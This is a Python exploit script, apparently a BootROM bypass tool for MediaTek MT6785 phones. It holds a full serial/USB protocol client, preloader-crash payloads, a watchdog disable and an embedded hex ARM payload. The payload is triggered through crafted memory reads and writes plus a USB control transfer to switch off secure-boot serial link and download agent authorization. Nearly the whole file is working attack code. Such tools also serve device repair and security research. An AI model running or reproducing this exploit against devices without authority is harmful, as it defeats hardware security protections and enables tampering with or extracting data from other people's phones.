#!/usr/bin/env python3

import argparse
import datetime
import struct
import time

import serial
import serial.tools.list_ports
from serial.serialutil import SerialException
import usb.core

BAUD = 115200
TIMEOUT = 5
VID = "0E8D"
PID = "0003"

# MT6785 (hw_code 0x813) parameters
MT6785_HW_CODE = 0x813
WATCHDOG_ADDRESS = 0x10007000
PAYLOAD_ADDRESS = 0x100A00
VAR_1 = 0xA

MT6785_PAYLOAD = bytes.fromhex(
    "01308fe213ff2fe12de9ff41434c44487c44264656f80c3b78441a6899689160"
    "5d6800f0c1f8304600f0bef83d48784400f0baf83c48784400f0b6f83b487844"
    "00f0b2f8012263691046002198473848784400f0a9f82f4b042102a8029300f0"
    "79f8a2694ff4e061324b92087b4443f822100b21e2699160226a1360e2691360"
    "636a0bb100221a602b4b7b449a6a002302b1136007ee153f284f0024dff8a080"
    "28481d4a7f44f8448df807307844039200f07af87a681368db07fcd40df10706"
    "01213046a84704ab9df80720234413f8043c934204d04046002400f065f8efe7"
    "db43012130468df8073000f033f816480134784400f058f8042cdbd113487844"
    "00f052f8124b7b44db6a984704b0bde8f08100bfa1a2a3a4a00a500520020000"
    "a80100009b010000a2010000b8010000ad010000f4010000a60100008c010000"
    "6b010000580100002d010000230100002a01000010b5054c7c4423689b689847"
    "2368bde81040db68184700bfd8000000054b7b445a6813689b06fcd5034b7b44"
    "9b681860704700bfbe000000b20000000a2808b5014602d10d20fff7e9ff0846"
    "bde80840fff7e4bf38b505460078002408b9204638bd0134fff7eaff285df7e7"
    "01000000456e746572656420002062726f6d20706174636865720a00436f7079"
    "7269676874206b3479307a2f626b65726c657220323032310a00523a5553420a"
    "00533a41434b0a00573a48616e647368616b650a000a463a48616e647368616b"
    "650a002e000a413a48616e647368616b650a0000a4e200001420001100200011"
    "6d743637383500008f4c000028000000cc2a1000b027100038281000606a1000"
    "d9ef0000"
)


def log(message):
    line = "[{}] {}".format(datetime.datetime.now(), message)
    print(line)

    with open("bypass_utility.log", "a") as out:
        out.write(line + "\n")


def to_bytes(value, size=1, endian=">"):
    formats = {1: "B", 2: "H", 4: "I"}
    if size not in formats:
        raise RuntimeError("invalid size")
    return struct.pack(endian + formats[size], value)


def from_bytes(value, size=1, endian=">"):
    formats = {1: "B", 2: "H", 4: "I"}
    if size not in formats:
        raise RuntimeError("invalid size")
    return struct.unpack(endian + formats[size], value)[0]


class Device:
    def __init__(self, port=None):
        self.dev = None
        self.preloader = False
        if port:
            self.dev = serial.Serial(port, BAUD, timeout=TIMEOUT)

    def find(self):
        if self.dev:
            raise RuntimeError("Device already found")

        log("Waiting for device")

        old = self.serial_ports()
        while True:
            new = self.serial_ports()

            if new > old:
                port = (new - old).pop()
                break
            elif old > new:
                old = new

            time.sleep(0.25)

        log("Found port = {}".format(port.device))

        if PID not in port.hwid:
            self.preloader = True

        self.dev = serial.Serial(port.device, BAUD, timeout=TIMEOUT)
        return self

    @staticmethod
    def serial_ports():
        """List available MediaTek serial ports."""
        result = set()
        for port in serial.tools.list_ports.comports():
            if hasattr(port, "hwid"):
                port_hwid = port.hwid
                port_device = port.device
            else:
                port_hwid = port[2]
                port_device = port[0]
            if VID in port_hwid:
                try:
                    s = serial.Serial(port_device, timeout=TIMEOUT)
                    s.close()
                    result.add(port)
                except (OSError, serial.SerialException):
                    pass

        return result

    @staticmethod
    def check(test, gold):
        if test != gold:
            test_str = "0x" + test.hex() if isinstance(test, bytes) else hex(test)
            gold_str = "0x" + gold.hex() if isinstance(gold, bytes) else hex(gold)
            raise RuntimeError("Unexpected output, expected {} got {}".format(gold_str, test_str))

    def handshake(self):
        while True:
            self.write(0xA0)
            if self.read(1) == to_bytes(0x5F):
                self.dev.flushInput()
                self.dev.flushOutput()
                break
            self.dev.flushInput()
            self.dev.flushOutput()

        self.write(0x0A)
        self.check(self.read(1), to_bytes(0xF5))

        self.write(0x50)
        self.check(self.read(1), to_bytes(0xAF))

        self.write(0x05)
        self.check(self.read(1), to_bytes(0xFA))

    def echo(self, words, size=1):
        self.write(words, size)
        self.check(from_bytes(self.read(size), size), words)

    def read(self, size=1):
        return self.dev.read(size)

    def read32(self, addr, size=1):
        result = []

        self.echo(0xD1)
        self.echo(addr, 4)
        self.echo(size, 4)

        assert from_bytes(self.dev.read(2), 2) <= 0xFF

        for _ in range(size):
            data = from_bytes(self.dev.read(4), 4)
            result.append(data)

        assert from_bytes(self.dev.read(2), 2) <= 0xFF

        return result[0] if len(result) == 1 else result

    def write(self, data, size=1):
        if not isinstance(data, bytes):
            data = to_bytes(data, size)
        self.dev.write(data)

    def write32(self, addr, words, check_status=True):
        if not isinstance(words, list):
            words = [words]

        self.echo(0xD4)
        self.echo(addr, 4)
        self.echo(len(words), 4)

        self.check(self.dev.read(2), to_bytes(1, 2))

        for word in words:
            self.echo(word, 4)

        if check_status:
            self.check(self.dev.read(2), to_bytes(1, 2))

    def get_target_config(self):
        self.echo(0xD8)

        target_config = self.dev.read(4)
        status = self.dev.read(2)

        if from_bytes(status, 2) != 0:
            raise RuntimeError("status is {}".format(status.hex()))

        target_config = from_bytes(target_config, 4)

        secure_boot = target_config & 1
        serial_link_authorization = target_config & 2
        download_agent_authorization = target_config & 4

        return bool(secure_boot), bool(serial_link_authorization), bool(download_agent_authorization)

    def get_hw_code(self):
        self.echo(0xFD)

        hw_code = self.dev.read(2)
        status = self.dev.read(2)

        if from_bytes(status, 2) != 0:
            raise RuntimeError("status is {}".format(status.hex()))

        return from_bytes(hw_code, 2)

    def get_hw_dict(self):
        self.echo(0xFC)

        hw_sub_code = self.dev.read(2)
        hw_ver = self.dev.read(2)
        sw_ver = self.dev.read(2)
        status = self.dev.read(2)

        if from_bytes(status, 2) != 0:
            raise RuntimeError("status is {}".format(status.hex()))

        return from_bytes(hw_sub_code, 2), from_bytes(hw_ver, 2), from_bytes(sw_ver, 2)

    def send_da(self, da_address, da_len, sig_len, da):
        self.echo(0xD7)

        self.echo(da_address, 4)
        self.echo(da_len, 4)
        self.echo(sig_len, 4)

        status = self.dev.read(2)
        if from_bytes(status, 2) != 0:
            raise RuntimeError("status is {}".format(status.hex()))

        self.dev.write(da)

        checksum = self.dev.read(2)
        status = self.dev.read(2)
        if from_bytes(status, 2) != 0:
            raise RuntimeError("status is {}".format(status.hex()))

        return from_bytes(checksum, 2)

    def jump_da(self, da_address):
        self.echo(0xD5)
        self.echo(da_address, 4)

        status = self.dev.read(2)
        if from_bytes(status, 2) != 0:
            raise RuntimeError("status is {}".format(status.hex()))


def exploit(device, payload):
    addr = WATCHDOG_ADDRESS + 0x50

    device.write32(addr, from_bytes(to_bytes(PAYLOAD_ADDRESS, 4), 4, "<"))
    cnt = 15
    for i in range(cnt):
        device.read32(addr - (cnt - i) * 4, cnt - i + 1)

    device.echo(0xE0)
    device.echo(len(payload), 4)

    status = device.read(2)
    if from_bytes(status, 2) != 0:
        raise RuntimeError("status is {}".format(status.hex()))

    device.write(payload)

    # clear 4 bytes
    device.read(4)

    udev = usb.core.find(idVendor=0x0E8D, idProduct=0x3)

    try:
        # noinspection PyProtectedMember
        udev._ctx.managed_claim_interface = lambda *args, **kwargs: None
    except AttributeError as e:
        raise RuntimeError("libusb is not installed for port {}".format(device.dev.port)) from e

    try:
        udev.ctrl_transfer(0xA1, 0, 0, VAR_1, 0)
    except usb.core.USBError as e:
        print(e)

    try:
        device.dev.timeout = 1
    except Exception:
        pass

    try:
        return device.read(4)
    except SerialException as e:
        print(e)
        return False


def get_device_info(device, no_handshake=False):
    if not no_handshake:
        device.handshake()

    hw_code = device.get_hw_code()
    hw_sub_code, hw_ver, sw_ver = device.get_hw_dict()
    secure_boot, serial_link_authorization, download_agent_authorization = device.get_target_config()

    print()
    log("Device hw code: {}".format(hex(hw_code)))
    log("Device hw sub code: {}".format(hex(hw_sub_code)))
    log("Device hw version: {}".format(hex(hw_ver)))
    log("Device sw version: {}".format(hex(sw_ver)))
    log("Device secure boot: {}".format(secure_boot))
    log("Device serial link authorization: {}".format(serial_link_authorization))
    log("Device download agent authorization: {}".format(download_agent_authorization))
    print()

    if hw_code != MT6785_HW_CODE:
        raise RuntimeError(
            "Unsupported hw_code {}; this script only supports MT6785 ({})".format(
                hex(hw_code), hex(MT6785_HW_CODE)
            )
        )

    return serial_link_authorization, download_agent_authorization


def crash_preloader(device, crash_method):
    print("")
    log("Found device in preloader mode, trying to crash...")
    print("")
    if crash_method == 0:
        try:
            payload = b"\x00\x01\x9F\xE5\x10\xFF\x2F\xE1" + b"\x00" * 0x110
            device.send_da(0, len(payload), 0, payload)
            device.jump_da(0)
        except RuntimeError as e:
            log(e)
            print("")
    elif crash_method == 1:
        payload = b"\x00" * 0x100
        device.send_da(0, len(payload), 0x100, payload)
        device.jump_da(0)
    elif crash_method == 2:
        device.read32(0)

    device.dev.close()
    return Device().find()


def main():
    parser = argparse.ArgumentParser(description="MT6785 BootROM SLA/DAA bypass utility")
    parser.add_argument("-s", "--serial_port", help="Connect to existing serial port")
    parser.add_argument("-f", "--force", help="Force exploit on insecure device", action="store_true")
    parser.add_argument("-n", "--no_handshake", help="Skip handshake", action="store_true")
    parser.add_argument(
        "-m",
        "--crash_method",
        help="Method to use for crashing preloader (0, 1, 2)",
        type=int,
        choices=[0, 1, 2],
        default=0,
    )
    arguments = parser.parse_args()

    device = Device(arguments.serial_port) if arguments.serial_port else Device().find()

    serial_link_authorization, download_agent_authorization = get_device_info(
        device, arguments.no_handshake
    )

    while device.preloader:
        device = crash_preloader(device, arguments.crash_method)
        serial_link_authorization, download_agent_authorization = get_device_info(
            device, arguments.no_handshake
        )

    log("Disabling watchdog timer")
    device.write32(WATCHDOG_ADDRESS, 0x22000064)

    if not (serial_link_authorization or download_agent_authorization or arguments.force):
        log("Device is already insecure (SLA and DAA disabled); use --force to run exploit anyway")
        return

    log("Disabling protection")
    result = exploit(device, MT6785_PAYLOAD)

    if result == to_bytes(0xA1A2A3A4, 4):
        log("Protection disabled")
    elif result:
        raise RuntimeError("Unexpected result {}".format(result.hex()))
    else:
        log("Payload did not reply")


if __name__ == "__main__":
    main()
